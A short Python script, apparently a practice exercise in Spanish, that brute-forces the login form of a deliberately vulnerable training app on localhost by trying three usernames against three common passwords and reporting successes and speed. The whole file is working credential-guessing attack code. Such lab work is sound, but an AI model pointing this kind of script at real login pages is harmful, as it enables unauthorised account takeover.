import requests
import time

url = "http://localhost:4280/vulnerabilities/brute/"
cookie = {"PHPSESSID": "2c8db2e4fa6e427b5d87e3dd9439fe05", "security": "low"}

headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "http://localhost:4280",
    "Connection": "keep-alive",
    "Referer": "http://localhost:4280/vulnerabilities/brute/",
    "Upgrade-Insecure-Requests": "1"
}

usuarios = ["admin", "gordonb", "smithy"]
contraseñas = ["123456", "password", "abc123"]

intentos = 0
exitosos = 0
start_time = time.time()

print("Iniciando ataque de fuerza bruta (security: low)...")
print("Usuarios a probar:", usuarios)
print("Contraseñas a probar:", contraseñas)
print("=" * 50)

for usuario in usuarios:
    for contraseña in contraseñas:
        intentos += 1
        
        params = {
            "username": usuario,
            "password": contraseña,
            "Login": "Login"
        }
        
        try:
            response = requests.get(url, params=params, cookies=cookie, headers=headers)
            
            if "Welcome to the password protected area" in response.text:
                exitosos += 1
                print(f"✓ Login exitoso! Usuario: {usuario}, Contraseña: {contraseña}")
            else:
                print(f"✗ Intento fallido: {usuario} / {contraseña}")
                
        except Exception as e:
            print(f"Error en la solicitud: {e}")

end_time = time.time()
tiempo_total = end_time - start_time
velocidad = intentos / tiempo_total if tiempo_total > 0 else 0

print("=" * 50)
print("Resumen del ataque:")
print(f"Total de intentos: {intentos}")
print(f"Logins exitosos: {exitosos}")
print(f"Tiempo total: {tiempo_total:.2f} segundos")
print(f"Velocidad: {velocidad:.2f} intentos/segundo")